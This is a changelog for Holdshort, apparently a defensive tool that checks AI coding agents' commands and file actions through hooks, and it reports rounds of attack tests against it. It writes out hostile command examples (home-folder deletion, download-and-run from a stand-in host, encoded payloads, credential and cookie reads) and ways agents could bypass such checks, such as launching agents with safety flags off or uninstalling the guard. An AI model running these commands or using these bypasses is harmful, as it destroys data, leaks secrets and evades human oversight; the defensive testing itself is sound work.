- `holdshort wrap` now adds Holdshort to Windsurf's Cascade hooks (`~/.codeium/windsurf/hooks.json`; the product is now called Devin Desktop and still reads that file). Shell commands, file edits, file reads and MCP tool calls are checked before they happen.
- Cascade hooks can only allow or block: exit code 2 blocks, and the agent is shown the reason. There is no way to make Windsurf ask. So a risky action is held and the question goes to the Holdshort dashboard; unanswered, it is blocked.
- What Windsurf does not give a hook: a command's output and a file's contents. Holdshort therefore cannot scan those for hidden instructions in Windsurf, which it does in Claude Code. MCP results are scanned.
- Windsurf's hook files are protected like the other apps'.
- Built from the published hooks reference and tested against that format, including the exit codes through the real entry point. It has not been run against the real app.

That makes seven: Claude Code, Codex, Cursor, Gemini CLI, GitHub Copilot CLI, Factory Droid and Windsurf. None of the seven has yet run a working session through Holdshort; Claude Code's hook is installed on one Mac.

## 0.21.0 (2026-12-20)

**A sixth coding agent: Factory Droid**

- `holdshort wrap` now puts Holdshort in front of Factory Droid's own tools (`Execute`, `Create`, `Edit`, `ApplyPatch`, `Read`, `FetchUrl` and its MCP tools), the same way it does for the other five. Droid's events have the shape of Claude Code's under different tool names, so every existing check applies: the shell reading, files a command starts, strict mode, undo snapshots, the log.
- Droid's "ask" answer only means "use your normal permissions", which at a high autonomy level is no question at all. Holdshort therefore never answers "ask" to Droid. A risky action is held and the question goes to the dashboard, as with Codex.
- The hook is written to `~/.factory/hooks.json` when that file exists and to `~/.factory/settings.json` otherwise, because Droid lets an event in `hooks.json` replace the same event in `settings.json`. Droid's settings and hook files are protected like the other apps': an agent that tries to edit them is refused.
- Built from Droid's published hook reference and tested against that format. It has not been run against the real app.
- Fixed on the way: after `holdshort wrap`, Gemini CLI and Copilot CLI were each announced as "Claude Code". The message now names the right app.

## 0.20.0 (2026-12-20)

**Round ten: knowing which file is about to run**

The third fresh round in a row on files, and the first test of the widened strict mode. This time each file's contents were plain (delete the home folder, nothing hidden) and the way it got started was not: a loop, `find -exec`, `xargs`, a git subcommand, a web server loading a module, a settings file for another tool. 44 attacks and 28 everyday actions.

First try, on 0.19.0: default mode stopped 22 of 44. Strict mode stopped 32 of 44 and interrupted 16 of the 28 everyday actions. HOL Guard stopped all 44 and interrupted all 28. Default mode interrupted 3 of the 28, under rules that were already there on purpose.

What the round showed: strict mode can only ask about a file Holdshort knows is being run. In 12 of the 44 it did not know, so strict mode said nothing. Reading a file was never the whole problem; finding it is the other half.

What changed:

- **A script handed to a program Holdshort does not know is read.** Until now a file was read only when a known interpreter or runner started it. Now the rule is the other way round: unless the program is one that only looks at, edits, moves or checks files (`cat`, `grep`, `git add`, `ruff`, `shellcheck`, `tar` and a few hundred more), a script file on its command line is read. `streamlit run dash.py`, `scrapy runspider spider.py`, `mix run x.exs` and tools nobody has listed are covered by the one rule.
- **Files started indirectly are found**: `for f in *.sh; do bash "$f"; done`, `find tools -name '*.py' -exec python3 {} \;`, `xargs python3 < list.txt`, `bash <(cat x.sh)`, `bash --rcfile rc.sh`.
- **Commands git runs**: `git bisect run ./x.sh` and `git rebase --exec`.
- **Modules a server loads**: `uvicorn app:app`, `gunicorn wsgi:app`, `flask --app app run`, `celery -A tasks worker`.
- **Commands kept in another tool's file**, judged when that tool runs them: `run:` steps in a workflow under `act`, `shell:` and `command:` in a playbook under `ansible-playbook`, a local `entry:` under `pre-commit`, `local-exec` under `terraform`, `execute_process` under `cmake`, a `deno.json` task, and the package script behind `turbo run`.
- **Shell escapes in a command file**: `!cmd` in a vim script, `\!` in a psql file, `.shell` in a sqlite file, `shell` in a gdb file.
- Fixed on the way: `shellcheck x.sh` asked about "sending to x.sh", because `x.sh` looked like a web address. A name that is a file in the folder is now treated as that file.

Looked-at files stay quiet: `cat`, `ruff check`, `git add`, `shellcheck`, `grep`, `black`, `cp` and `tar` on a file that deletes the home folder all pass.

Three rounds, three first-try scores near one half (19 of 48, 17 of 46, 22 of 44). The honest reading is that default mode will keep missing about half of file-borne attacks it has not seen, and strict mode fewer but not none. Still checked on Linux only.

## 0.19.0 (2026-12-20)

**Strict mode now covers files, because two rounds showed reading them is not enough**

Rounds eight and nine both found the same thing: when the danger is in a file, a list of known moves catches what is on the list. Each fix added to the list, and the next fresh list still found gaps. The default mode stays that way on purpose, because it is what keeps Holdshort quiet. Strict mode is for people who want the other trade, and until now it did nothing for this case: it only held programs with no rule, and stopped no more of rounds eight and nine than the default did.

- In strict mode, a command that runs a script, or a step kept in a Makefile, `package.json`, justfile, Taskfile, `tox.ini`, `composer.json` or `pyproject.toml`, is held the first time that file or step is seen as it reads now. The reason says so: "first time running report.py as it reads now".
- The yes is remembered by the file's contents. The same file run again asks nothing. Change it and it asks again. The files a script loads count too.
- Nothing changes with strict mode off.

The cost, measured on the 83 everyday actions of rounds eight and nine, each of which runs a file strict mode has never seen: 79 are interrupted on first sight (they were 9 before this change). In use the question comes once per version of a file. There is no first-try attack number for this yet; it needs a fresh round.

## 0.18.0 (2026-12-20)

**Round nine: the same idea through other doors**

Round eight was fixed in 0.17.0. Round nine asked whether the fix was general or only covered the doors round eight had used: 46 fresh attacks and 37 everyday actions through other task files, other languages and other spellings. Holdshort 0.17.0 stopped 17 of the 46. The fix had not been general. HOL Guard, run as installed, stopped all 46 and interrupted all 37 everyday actions. Holdshort interrupted 3 of the 37, all under rules that were already there on purpose (writing a git hook, writing `.env`, a first push to a remote).

What changed:

- **More files a command starts without naming**: a justfile recipe (`just build`), a Taskfile task (`task clean`), `tox.ini` commands, `composer.json` scripts, tasks kept in `pyproject.toml` for poe, pdm and hatch, a cargo build script and `src/main.rs`, a Gradle build file, the install scripts of npm workspace packages, a file a Makefile includes, and a pytest plugin named in `pytest.ini`.
- **Git hooks.** `git commit`, `push`, `merge`, `checkout` and `rebase` run hook files. If the repository has them in `.git/hooks`, `.husky` or `.githooks`, they are read first. `--no-verify` skips the hooks, so nothing is read.
- **Containers.** A compose file that mounts the home folder, the system root or the Docker socket is judged like the same `docker run -v`. Separately, `docker run -v ~:/host` itself used to pass as ordinary container work; handing a container the home folder or the keys in it now asks, and so does building an image with the whole home folder as its context.
- **Other languages get a thinner reading**: Rust, Java, Kotlin, C, C++, Swift, Lua, R, Julia, awk, sed, Gradle files and a notebook's code cells. The quoted text they hand to something that runs commands (`system("...")`, `Command::new("sh")`, `Runtime.exec`, `os.execute`, `commandLine`) is judged as a command, and deleting the home folder is recognised in each. A compiler invocation counts: `gcc clean.c -o clean && ./clean` reads `clean.c`.
- **Other spellings**: `rm(homedir(), ...)` from `fs/promises`, shelljs `rm('-rf', '~/*')`, code fetched over the network and run at once (`exec(urlopen(...).read())`, `fetch(...).then(t => eval(t))`: refused like `curl | sh`), key files sent through an upload call or a raw socket, the browser's cookie store.

Checked for false alarms on real files: 1,500 C sources and headers (0 held), 1,500 Go files (2), 1,422 JavaScript files from installed packages (0), 3,000 Python package files (11, most of them one file that reads `.netrc` and the files importing it), 354 Lua, R, awk and sed files (1).

Limits: two rounds running, a fresh list found the same kind of gap. There are more task runners and more languages than are on this list, and the thinner reading only sees commands written out in quotes. Still checked on Linux only.

## 0.17.0 (2026-12-20)

**Round eight: the danger is in a file, and the command only starts it**

A fresh round of 48 attacks and 46 everyday actions, written before any run. In every case the agent first writes one or more files, then runs a short command: `python3 run.py`, `make build`, `npm test`, `pip install -e .`, `pytest`. Holdshort 0.16.0 stopped 19 of the 48, its worst first try in eight rounds. HOL Guard, run as installed, stopped all 48 and also interrupted all 46 everyday ones: it holds a script run whatever the script says. Holdshort interrupted 3 of the 46, all on purpose (two first-time packages through `npx`, one script that shares the folder on the network).

What the 29 misses were, and what changed:

- **A file the script loads.** `run.py` was harmless and its `import helper` was not. Local imports are now followed: Python `import`, JavaScript and TypeScript `require` and `import`, Ruby `require_relative`, Perl `require`, PHP `include`, shell `.` and `source`, and a script that a script starts. Three steps deep, twelve files at most. Only files that exist in the project are followed, so the standard library and installed packages are not.
- **A file the command never names.** `make build` is now judged by the Makefile's recipe for `build` and what it depends on; `npm test`, `npm install`, `npm run x` and the pnpm, yarn and bun forms by the `package.json` scripts they set off, including the `pre` and `post` steps; `pip install .` by `setup.py`; `pytest` by `conftest.py` and the test files named; `rake`, `nox`, `invoke`, `fab` by their task file. Each step is judged exactly as the same command typed would be.
- **Other ways to reach a file**: `python3 -m tools.clean`, `node -r ./preload.js`, `NODE_OPTIONS`, `PYTHONSTARTUP`, `BASH_ENV`, `sh < steps.txt`, `python3 < job.txt`, a one-liner that calls `runpy.run_path` or imports a local file, and `go run`.
- **Things no rule looked for inside a file**: the home folder under another name (`home = Path.home()` then `rmtree(home)`), going through the home folder deleting, posting every environment variable, a reverse shell, code decoded from scrambled text at run time (when the text is right there it is decoded and judged), writes to startup files, SSH's authorized keys, git hooks and the agent's own settings, deleting cloud resources through an SDK, dropping a database, encrypting files and deleting the originals, and overwriting files in bulk with empty or random data.
- A one-liner with a semicolon inside its quotes was cut in two when looking for script files. Fixed.

Checked for false alarms: 954 standard-library Python files (6 held), 800 Perl modules (3), and the `package.json` scripts of 168 installed packages run as `npm install`, `npm test` and `npm run` (31 of 1,142 held, for publishing, pushing, `git clean` and broad deletes: the same answers the commands get when typed).

`holdshort prove` has two more two-step cases, and the scoreboard in `bench/` has round eight with its files.

Limits, stated plainly: this is a list of known moves, not understanding. A script that damages the project some other way passes. One of the 48 (overwriting every file with zeros) is caught only by its tell-tale zeros; the same loop writing wrong text would look like a code formatter. Code a script downloads or builds while running is not followed. And these checks were run on Linux only: GitHub is still not starting test runs for this repository.

## 0.16.0 (2026-12-20)

**A script file is read like the same code typed inline**

`python3 -c "shutil.rmtree(home)"` was refused. The same line saved as `cleanup.py` and run with `python3 cleanup.py` passed, as "runs a script". Only shell scripts were read before running; other languages were searched for a handful of never-routine patterns. Agents do most real work by writing a file and running it, so this was the widest gap left.

- A Python, JavaScript, TypeScript, Ruby, Perl or PHP file is now read before it runs, the way inline code already was. Commands it hands to the shell (`subprocess.run`, `os.system`, `execSync`, backticks) are judged like any command: a script that force-pushes asks, exactly as the force-push would. Deleting the home folder, the current folder or the system is refused in any of these languages.
- A file that reads key or password files (`~/.ssh`, `.aws/credentials`, `.netrc`, the browser's saved logins) and also has network code asks.
- It is read whatever starts it: `python3 job.py`, `./job.py`, `uv run job.py`, `poetry run python job.py`, `node job.js`, `bun job.ts`, `deno run -A job.ts`, `tsx job.ts`, `sudo python3 job.py`, inside `bash -c`.
- A file is not held merely for importing `subprocess` or a network library, as a one-liner is. Read over 1,500 Python files from the standard library and installed packages, none was held.
- `holdshort prove` shows it as a two-step case: the same file passes when it prints a count and is refused once rewritten to delete the home folder.

Limits: the reading follows what one file spells out. Code spread across several files, built at run time or downloaded by the script is not followed, and neither are the files a test runner loads.

## 0.15.0 (2026-12-20)

**Strict mode**

Holdshort lets a program it has no rule for run, and logs it. That is why it is quiet, and it is the main way fresh attacks have got past it. `holdshort strict on` holds such a program the first time an agent runs it and remembers it after a yes. What your agents already ran through Holdshort is known from the start.

- Measured on 565 everyday actions from the built-in list and four comparison rounds, with each yes remembered: 15 extra questions, one per program not seen before.
- On round seven's fresh attacks (below), strict mode stopped 46 of 48 on first try; the default stopped 44.
- Off by default. Turning it off needs a person at the keyboard; an agent that runs `holdshort strict off` is refused. A policy file can force it on or off.
- `holdshort doctor` says whether it is on.

**Round seven, and the scoreboard is in the repository**

48 attack commands and 36 everyday ones, written before either tool saw them: other tools' saved secrets, cloud uploads, databases, containers, scheduled jobs, shells handed to another computer, watching the screen and keyboard.

- First try: Holdshort stopped 44 of 48 (46 in strict mode), HOL Guard 3.62.0 all 48. Holdshort interrupted 7 of the 36 everyday actions, HOL Guard 24.
- The four misses, now closed: deleting a storage bucket (`aws s3 rb`), a `pip.conf` that points installs at another server, a shell handed over through `openssl s_client`, and `script` recording the terminal to a hidden file.
- Six of the seven interruptions were mistakes, now fixed: `redis-cli ping` and a `get`, `mongosh --eval 'db.stats()'`, `security find-certificate`, `at -l`, `socat -V`. The seventh, `python3 -m http.server`, shares the folder with the network and still asks.
- Writing a package manager's settings file (`pip.conf`, `.npmrc`, `.cargo/config.toml` and others) so that it downloads from an unfamiliar server asks.
- All seven rounds are in `bench/`: 365 attacks and 320 everyday actions, each with both tools' recorded first-try answer, and `bench/run.py`, which reruns them against the current Holdshort and against any other tool that speaks Claude Code's hook protocol. A test fails if the file stops matching the published totals or if the current version lets any of the 365 through.
- `holdshort prove` runs 310 attacks and 287 everyday actions now.

Totals over seven rounds: 365 fresh attacks, 251 stopped on first try (HOL Guard 357); 320 everyday actions, 26 interrupted on first try (HOL Guard 225).

**Windows:** a path such as `/tmp/helper` in a command counts as a temporary folder there too. The shells agents use on Windows (Git Bash, WSL) have a `/tmp`, and the rule for programs started out of a temporary folder had been reading it as a folder inside the project. The scoreboard test caught it on the Windows test run.

**The README leads with what people feel first**: fewer questions, then the numbers, including the ones Holdshort loses, then trying it on your own history.

## 0.14.0 (2026-12-20)

**A third faster**

Every action an agent takes starts Holdshort's check as a new process. Measured from a clean install on a small two-core machine, that took 87 ms; it takes 59 ms now (55 ms with no policy file), and a file edit 54 ms. The earlier note that the time was "nearly all Python starting up" was wrong: Python starts in about 10 ms, and loading Holdshort took 57 ms. It takes 19 ms now.

- The 120 patterns in the rule files were all built at start, whatever the action. Each is now built the first time it is used. A test builds them all, so a bad pattern cannot hide behind a path no test takes.
- Four small classes used the standard library's `dataclasses`, which loads `inspect` to write them. A 60-line stand-in does what those four need.
- `shutil`, `subprocess`, `difflib`, `secrets` and `tomllib` are loaded when something needs them, not at start.
- A test fails if any of these comes back into the start-up path.

The rules themselves did not change: the same 860 tests and the attack test pass before and after.

**Getting ready to be public**

- `holdshort doctor` ended with "All good." directly under a warning that a coding agent's shell and file tools were unchecked. It now says what needs attention and exits with 1.
- The test run now includes macOS with Python 3.14, the pair this was first installed on.
- Dependency audit (pip-audit, 13 packages as installed): no known vulnerabilities. Static scan (Bandit, medium and high, 10,685 lines): 15 flagged lines, read one by one. Ten are database statements built from fixed text and placeholders, four open fixed or `https://`-only addresses, one is the word `/tmp` in a test case. None is a weakness.
- A clean install from the built package into an empty home folder: `wrap`, four actions through the exact command it wrote into the app's settings (allowed, refused, refused, asked), `log`, `verify`. All as expected.
- The quick start in the README works from nothing (it assumed a checkout). The example settings file no longer names a particular state as governing law.

## 0.13.0 (2026-12-20)

**One command downloads, a later one runs**

Until now every shell command was judged alone. `curl … | sh` was refused, and a download and a run inside one command asked, but an agent that works one step at a time got past both: `curl -sLO https://x.example/install.sh`, then `sh install.sh`. Each step is routine. The two round-six cases left open were of this kind.

- **A download leaves a note.** When a command saves a file from the internet (`curl -o`, `curl -O`, `curl … > file`, `wget`, `aria2c`), Holdshort remembers the file and where it came from, for seven days. A later command that runs that file, in any of the ways the analyzer already follows (`./tool`, `sh install.sh`, `python3 setup_env.py`, `source env.sh`, inside `sh -c`), is held with the reason "runs a file that an earlier command downloaded (install.sh, from x.example)".
- **Installing or opening it counts.** `dpkg -i`, `rpm`, `installer`, `pip install`, `npm install`, `gem install`, `brew install` and `open` on a downloaded file ask with the same reason. Opening a downloaded picture, PDF, spreadsheet or archive does not.
- **The note follows the file.** `mv`, `cp`, `install` and `ln` carry it to the new name.
- **Reading is not running.** `head`, `cat`, `tar xzf`, `sha256sum` and passing the file to your own script as data stay quiet.
- **One yes is enough.** After a person allows the run, that file is not asked about again, unless it is downloaded again.
- **Cloned repositories, too.** `git clone` (and `gh repo clone`) in one command and `cd repo && npm install`, `make` or `bash repo/setup.sh` in the next now asks the first time, "first time running code from the repository github.com/owner/name", exactly as the same two steps written as one command already did. After a yes, that repository's code runs without questions. Reading the clone never asks.
- The note does not depend on the ten minutes of extra care that follow outside content, or on the app reporting back that the command ran.
- `holdshort prove` shows both as two-step attacks, next to the two it already had.

**A program started straight out of a temporary folder**

One of the two round-six cases left open: `chmod +x /tmp/helper && /tmp/helper --install`, where an earlier step left the file. A program run directly from `/tmp`, `/var/tmp`, `/dev/shm`, the macOS per-user temporary folder or the Windows one is held, unless it is a script Holdshort can read first, in which case it is read and judged like any other script. A project that itself lives in a temporary folder is left alone. Compiling into `/tmp` and running the result asks.

**A commit hook from a repository nobody here has used**

The other round-six case left open. A `.pre-commit-config.yaml` names repositories, and pre-commit fetches each one and runs its code at the next commit without asking. Writing that file with a file tool now asks the first time for each repository it names, the same first-time question as for a package or a clone. The hook repositories nearly every project uses (`pre-commit`, `psf`, `astral-sh`, `PyCQA` and a dozen more) and `repo: local` do not ask. After a yes, that repository is known. `holdshort prove` runs 306 attacks now.

Limits, stated plainly: only downloads made by a shell command are noted, not a file the agent wrote with its file tool from text it fetched. A file unpacked from a downloaded archive is not followed. Folders are followed through `cd` within one command, roughly.

**Fixes**

- A path that names a user who does not exist (`~nobody/x`) made the check stop with an error instead of an answer. The command was refused, which is the safe side, but with no reason given. It is judged like any other path now.
- The same repository written as `…/name.git` and as `…/name` counted as two different repositories, so the first-time question could come twice. They are one now.
- The attack test's columns line up for long group names.
- **The website answered before reading what was posted.** A page that sends you to "confirm it's you" replied without reading the form, and on Windows that can reset the connection and lose the reply. It failed once in the Windows test run. Every early answer now reads the posted body first.
- The sample output in the README was two versions old.

## 0.12.0 (2026-12-19)

**Round six against HOL Guard: new ground, and a weak first try**

91 attack commands in areas the earlier rounds had not touched: the file tools instead of the shell, other AI agents, macOS itself, secrets that other programs keep, other computers, remote scripts. First try: Holdshort stopped 38, HOL Guard 88. Two that got past both, searching the whole home folder for keys with the Grep and Glob tools, now ask. What Holdshort learned:

- **Another AI agent started where the checks don't reach.** `HOME=/tmp/x claude -p …` and `CLAUDE_CONFIG_DIR=…` are refused: they start an agent with no safety layer installed. Agents started with their permission checks off (`--dangerously-skip-permissions`, `--yolo`, `codex --dangerously-bypass-approvals-and-sandbox`, `gemini -y`), and tools Holdshort has no check inside (`aider --yes-always`, `interpreter -y`), ask. Removing Holdshort with `pip uninstall` or `claude plugin uninstall` is refused.
- **A tool with no rule of its own.** If it is handed a whole command line (`hyperfine 'rm -rf ~'`, `pm2 start '…'`) or the name of a known program and its arguments (`gosu user rm -rf ~`, `sshpass … ssh …`), that command is judged; the most this does is ask. If it is pointed at another computer (`./xmrig -o pool.example:3333`, `mytool --api https://…`), the address is remembered like any other destination: the first time asks, later times don't.
- **Code run straight from a web address** (`deno run https://…`, `npx https://gist…`, `nix run github:…`) asks the first time for that address.
- **The file tools.** Writing an AI app's tool-server file (`.mcp.json`, `.cursor/mcp.json`, the Claude desktop config, `~/.codex/config.toml`) and `~/.aws/config` asks.
- **This Mac.** Opening something that runs (`open x.command`, an app or installer, a file in Terminal), a browser with its remote-control port open, copying into `/Applications` or a system folder, `shortcuts run`, security settings changed with `defaults write`, and `pkill -u` ask.
- **Secrets other programs keep.** rclone, Maven, Gradle, age and sops keys, vault tokens, database shell histories, crypto wallets, `gpg --export-secret-keys`, `kubectl config view --raw`, `docker exec … env`, `set | grep key`.
- **Other computers.** `ssh-copy-id`, `sshfs`, `sshuttle`, `chisel` and other tunnel and VPN clients, `ansible` and `ansible-playbook` against real hosts.
- **Spelled another way.** `printf '\162\155 -rf ~' | sh` and `echo -e '\x72\x6d …' | bash` are decoded first; a program picked with a wildcard (`/bin/r? -rf ~`) asks; moving `~/Documents` into a temp folder, deleting personal files outside the project, a second `-exec` on `find`, `npm pkg set scripts.postinstall=…`, an editor extension installed from a file, and a file sized to fill the disk all ask.

Two of the 91 still pass, on purpose for now: running a program that an earlier step left in `/tmp`, and a pre-commit config that names an unknown repository.

On 112 fresh everyday actions Holdshort interrupted 3 (HOL Guard 81); all three were mistakes and are fixed: `ssh -V`, `nc -z localhost 5432`, and a POST to `localhost:8000` written without `http://`.

Across all six rounds: 317 fresh attack commands, 207 stopped on first try (HOL Guard 309). `holdshort prove` now runs 305 attacks and 281 everyday actions.

**Windows**

- Secret and key files are recognised when the path uses backslashes. Before this, a file tool writing `C:\Users\me\.ssh\authorized_keys` was not treated as touching a key file; the first test run on Windows caught it. Every file-tool attack in the attack test is now also replayed with a Windows-style path.

**Fewer false alarms**

- The rule for a program picked with a wildcard no longer fires on shell `case` patterns and awk patterns. Run over 21,272 lines from 850 real shell scripts, 0.12.0 asks about 31 lines that 0.10.3 let through and lets through 6 that it asked about.

**The old name**

- The repository no longer has a `belay` folder at the top; the two-line forwarder that keeps an old install working lives in `compat/`.
- `holdshort wrap --renamed` points anything set up under the old name at the new one and protects nothing new. The Mac app runs it on update.
- The screenshots, which still showed the old name, are replaced by one of the current dashboard.

## 0.11.0 (2026-12-19)

**A dangerous command is judged the same wherever it hides**

Two more side-by-side rounds with HOL Guard, 139 attack commands written fresh each time before either tool saw them. First try: round four, Holdshort stopped 54 of 65 and HOL Guard 65; round five, after the fixes below, 57 of 74 and HOL Guard 73. Every miss is closed, and this time the fixes are rules about how commands get started, not a list of the commands that slipped through:

- **Project runners and wrappers are looked through.** `uv run`, `poetry run`, `bundle exec`, `npm exec`, `conda run`, `mise exec`, `op run --`, `aws-vault exec`, and wrappers such as `strace`, `parallel`, `caffeinate`, `flock`, `script -c`, `env -S`, `su -c`, `watch`, `screen` and `tmux` no longer hide the command they start. `uv run rm -rf ~` is refused like `rm -rf ~`.
- **Inline code is read for the commands it starts.** `python -c`, `node -e`, `ruby -e`, `perl -e`, `php -r`, `lua -e`, `Rscript -e`, here-documents and here-strings: a command the code hands to the shell is judged like any other, and code that deletes the home folder is refused. Code that only runs programs it spells out, all of them routine (`subprocess.run(['git', 'diff', '--stat'])`), no longer asks at all.
- **Programs that take a command as an argument.** vim `-c '!…'`, emacs `--eval`, gdb `-ex 'shell …'`, awk `system()`, sed's `e` command, `tar --checkpoint-action` and `--use-compress-program`, `rsync -e`, `man -P`, `sqlite3 .shell`, `psql \!` and `COPY … PROGRAM`, `trap`, `make -f -` and `--eval`, `cmake -E rm`, and git's `rebase --exec`, `bisect run`, `submodule foreach`, pager, editor, alias and ssh settings.
- **Environment variables that carry a program or load code.** `GIT_SSH_COMMAND`, `PAGER`, `EDITOR`, `LESSOPEN` and the like are read as the command they are; `LD_PRELOAD`, `DYLD_INSERT_LIBRARIES`, `BASH_ENV`, `NODE_OPTIONS=--require` ask. A temporary folder put first on `PATH` asks.
- **New sources of code are asked about once.** Cloning a repository and building it in the same command, adding a submodule, and running a container image that has an owner in its name (`someone/image`) ask the first time and are remembered, like first-time packages. Official images (`node`, `postgres`) and a plain `git clone` do not ask.
- **More ways of weakening the computer ask**: turning off certificate checks (`npm config set strict-ssl false`, `GIT_SSL_NO_VERIFY`, pip `--trusted-host`), sending traffic through another computer (`HTTPS_PROXY` to a remote host), replacing a command on the path (`ln -sf /tmp/x ~/.local/bin/git`), `xattr -c`, a Python `.pth` file in site-packages, an editor task set to run when the folder opens.
- **More ways of collecting secrets ask**: searching the whole home folder for keys or passwords, reading shell history, `terraform state pull`, `heroku config`, `aws configure get aws_secret_access_key`, a name lookup built from another command's output, copying a credentials folder with rsync.
- Emptying files (`truncate -s 0`, also through `find -exec`), and `find` deleting outside the project, ask.

**Asks less**

The same rounds measured noise on 130 fresh everyday commands. In round four Holdshort interrupted 12 of 52: four on purpose (publishing or discarding work) and eight that were noise. Those eight no longer ask:

- Deleting build leftovers with `find` inside the project (`find . -name '*.pyc' -delete`, `__pycache__`).
- `chmod -R` inside the project, unless it opens files to everyone or sets a setuid bit.
- Everyday git settings (`user.name`, `core.autocrlf`, `pull.rebase`, `init.defaultBranch` and about sixty more), also with `-c`. Settings that make git run a program still ask.
- A read-only statement to the project's own database (`psql -c "select …"`, `sqlite3 db '.tables'`). A remote host, or anything that writes, still asks.
- `rsync --delete` into a folder of the project, `git clean` limited to one folder, reading a public key or `known_hosts`.
- Deleting a temporary folder the same command made with `mktemp`.
- `gh run watch`, `gh pr checkout`.

In round five it interrupted 4 of 78, three of them noise that is also fixed. HOL Guard, run as installed and before any setup, interrupted 38 of 52 and 59 of 78.

Checked for side effects on 21,272 one-line commands taken from 850 real shell scripts: 15 now ask that did not before, and 6 stopped asking. All 139 attack cases and 125 of the everyday commands are part of `holdshort prove`, which now runs 216 attacks and 169 pieces of everyday work.

Limits that stay: these are still rules about text. A program nobody has written a rule for, or a command built at run time from pieces, can hide what it does; the hidden-program rule catches the common forms and nothing proves it catches all of them.

## 0.10.3 (2026-12-19)

**Gaps found by running Holdshort side by side with HOL Guard**

The same 105 cases went through both tools. On 18 cases written fresh from the categories HOL Guard advertises, Holdshort stopped 8 and HOL Guard 17. These are the ten it let through, now closed:

- Downloading a program, marking it runnable and running it in one command is refused.
- Writing a script and running it in the same command asks, because the file can't be read before it exists.
- Printing a secret from the environment (`echo $AWS_SECRET_ACCESS_KEY`, `printenv STRIPE_API_KEY`) asks. Using one in a request header does not.
- Touching a browser's saved logins or cookies asks.
- Installing or running a package by name asks the first time that package is seen (`[guard] new_packages = "ask"`). Installing from a lockfile or requirements file does not.
- Installing straight from a web address or git repository asks.
- `claude mcp add` and the same in other AI apps asks.
- Writing text that contains a live-looking key (AWS, GitHub, OpenAI-style, Slack, a private key block) asks.

What the same run showed in Holdshort's favor: it interrupted none of 42 everyday commands, and it held a web fetch with data packed into the address, which HOL Guard let through. HOL Guard was run fresh and not set up, where it sends most build, test and git commands for review; a set-up install may remember approvals, and that was not tested.

A second round of 26 fresh cases in other areas: Holdshort stopped 18, HOL Guard 23. Three got past both. All eight that got past Holdshort now ask:

- Writing to the files an AI agent reads as standing instructions (`CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `.cursorrules`, Copilot instructions, Cursor rules), from a file tool or the shell. One bad write there turns into every later session.
- Pointing npm, pip and others at a different registry, by config or by flag.
- Removing macOS's quarantine mark from a download.
- Erasing shell history.
- Reaching into mail, messages, contacts, notes or browsing history.

A third round of 43 cases, half of them written to slip past the round-one fixes: Holdshort stopped 32, HOL Guard all 43. The eleven that got past Holdshort are closed:

- A download saved with `>` instead of `-o`, and a downloaded file started through `sh -c`, are refused like any other download-and-run. Downloading a script and running it in one command is now refused too (it used to ask).
- Printing the environment (`env`, `printenv`, `env | grep -i key`), reading `/proc/.../environ` or other programs' environment with `ps e`, and inline code that reads a secret-named variable all ask. Looking up one harmless name (`env | grep PATH`, `printenv PATH`) does not.
- Reading stored passwords (`git credential fill`, `op read`, `security find-generic-password`, `pass show`, `vault read`) asks.
- Opening a tunnel from the internet to this computer (`ngrok`, `cloudflared tunnel`, `tailscale funnel`) asks.
- Dumping a database from another computer asks; a local one does not.

Twenty-two of the new attack cases are part of `holdshort prove` (77 attacks now).

## 0.10.0 (2026-12-19)

**Belay is now Holdshort**
- Another security tool for AI agents already uses the name Belay, so this one has a new name: Holdshort, after the instruction a pilot gets to stop short of the runway until cleared. The command is `holdshort`, the package is `holdshort`, the Mac app is `Holdshort.app`.
- Nothing already installed breaks. `belay` still works as a command. Apps that were set up under the old name keep running their check through a small forwarding package, and `holdshort wrap` rewrites them to the new name. An existing `~/.belay` folder, its database, `BELAY_HOME`, and an organization policy in `/etc/belay` are all still used where they are.
- Agents are refused when they try to run or edit Holdshort under either name.
- Entries below this one say "Holdshort" where they said "Belay" when they were written.

## 0.9.3 (2026-12-19)

**Two more coding agents: Gemini CLI and GitHub Copilot CLI**
- `holdshort wrap` now also adds Holdshort to Gemini CLI (`~/.gemini/settings.json`) and GitHub Copilot CLI (`~/.copilot/settings.json`) when they are installed. Their shell, file and web tools go through the same checks as Claude Code's.
- Gemini CLI has no "ask" answer, so anything that needs a person is held in Holdshort (dashboard, notification) and an unanswered question is a refusal. Holdshort never answers "allow" to Gemini: when it has nothing to say, Gemini's own confirmation still applies.
- Copilot CLI can ask the person itself, so questions go back to it. In Copilot's own autopilot mode it treats a question as a refusal.
- Agents can't edit those two settings files to remove the check.
- Both are built from the apps' published hook references and tested against those formats. Neither has been run against the real app yet.

**Safer with apps Holdshort doesn't know well**
- A shell tool that names its command differently is still read; if Holdshort can't tell which text is the command, it asks instead of letting it through.

## 0.9.2 (2026-12-15)

**Holdshort.app: one thing to double-click on a Mac**
- The first time, it asks, then installs Holdshort from the copy inside the app (nothing is downloaded), adds it to Claude Code, Codex, Cursor and the other AI apps it finds, and opens the dashboard. After that, opening it opens the dashboard, and updates Holdshort if the app carries a newer version.
- Nothing is changed before you answer the first question. No Terminal window.
- Built with `python packaging/macos/build_app.py <wheel>`. It needs Python 3.11 or newer on the Mac and says so if it's missing. It isn't signed or notarized yet, so a copy downloaded from the internet will be stopped by macOS until it is.
- The dashboard's first screen now offers the two things that work before any agent has acted: the attack test and a look through your history.

## 0.9.1 (2026-12-14)

**A new dashboard (`holdshort dashboard`)**
- Rebuilt around six sections: Today, Activity, Routine, Attack test, Undo, Setup. It says in one sentence whether you're protected and what needs you, shows the last 14 days, and strings the latest actions on one line with the ones Holdshort held or refused marked.
- Every entry shows the thing itself (the command that ran, the file that changed, the address fetched), not only the tool's name.
- Routine: turn autopilot on or off, see and take back routine commands, and look through your Claude Code history for more, from the page.
- Attack test: run it from the page and see one square per attack; try your own command.
- Undo: put back a whole agent session from the page. It shows the files first and asks.
- Setup: which coding agents are watched, the audit log check (including clock changes), exports.
- Activity can be filtered (held, refused, alerts) and searched.
- Still one file with nothing loaded from the internet, still opens only through the private link from your terminal.
- `holdshort learn --json` prints what it found without changing anything.

## 0.9.0 (2026-12-14)

**It learns your routine (`holdshort learn`, `holdshort habits`)**
- Reads your Claude Code history for commands you ran three or more times, that Holdshort asks about every time, and that you never stopped. Shows them with counts and how many questions would be left, and you choose which become routine.
- A routine command is one command plus one reason. `git push` being routine does not cover `git push --force`, anything else risky on the same line, a destination you've never sent to, or the ten minutes after an agent reads outside content.
- Deleting, sending data out by hand, administrator commands, shells and interpreters can never be routine. Only a person at a keyboard can add one; every change is in the audit log.
